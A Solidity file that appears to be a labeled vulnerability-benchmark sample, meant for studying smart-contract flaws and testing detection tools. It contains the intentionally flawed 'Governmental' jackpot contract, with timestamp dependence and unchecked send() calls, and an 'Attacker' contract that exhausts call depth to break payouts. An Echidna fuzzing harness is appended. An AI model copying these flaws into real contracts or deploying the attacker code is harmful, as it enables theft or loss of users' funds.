/*
 * @source: http://blockchain.unica.it/projects/ethereum-survey/attacks.html#governmental
 * @author: -
 * @vulnerable_at_lines: 27
 */

//added pragma version
pragma solidity ^0.4.0;

contract Governmental {
  address public owner;
  address public lastInvestor;
  uint public jackpot = 1 ether;
  uint public lastInvestmentTimestamp;
  uint public ONE_MINUTE = 1 minutes;

  function Governmental() {
    owner = msg.sender;
    if (msg.value<1 ether) throw;
  }

  function invest() {
    if (msg.value<jackpot/2) throw;
    lastInvestor = msg.sender;
    jackpot += msg.value/2;
    // <yes> <report> TIME_MANIPULATION
    lastInvestmentTimestamp = block.timestamp;
  }

  function resetInvestment() {
    if (block.timestamp < lastInvestmentTimestamp+ONE_MINUTE)
      throw;

    lastInvestor.send(jackpot);
    owner.send(this.balance-1 ether);

    lastInvestor = 0;
    jackpot = 1 ether;
    lastInvestmentTimestamp = 0;
  }
}

contract Attacker {

  function attack(address target, uint count) {
    if (0<=count && count<1023) {
      this.attack.gas(msg.gas-2000)(target, count+1);
    }
    else {
      Governmental(target).resetInvestment();
    }
  }
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
contract EchidnaHarness {
    Governmental public target;
    uint256 public won;

    constructor() public payable {
        // Governmental's constructor requires msg.value >= 1 ether
        target = (new Governmental).value(1 ether)();
        require(address(target).balance == 1 ether, "SETUP: target not funded");
        require(target.jackpot() == 1 ether, "SETUP: jackpot not initialized");
    }

    // record any ether sent back to us (e.g. jackpot payout)
    function () public payable {
        won += msg.value;
    }

    // become lastInvestor by investing the required minimum amount
    function invest() public {
        uint amount = target.jackpot() / 2;
        target.invest.value(amount)();
    }

    // attempt to trigger the timestamp-gated payout; Echidna will warp
    // block.timestamp forward across calls until the ONE_MINUTE gate opens
    function resetInvestment() public {
        target.resetInvestment();
        assert(won == 0); // must NEVER receive a payout via timestamp manipulation
    }
}
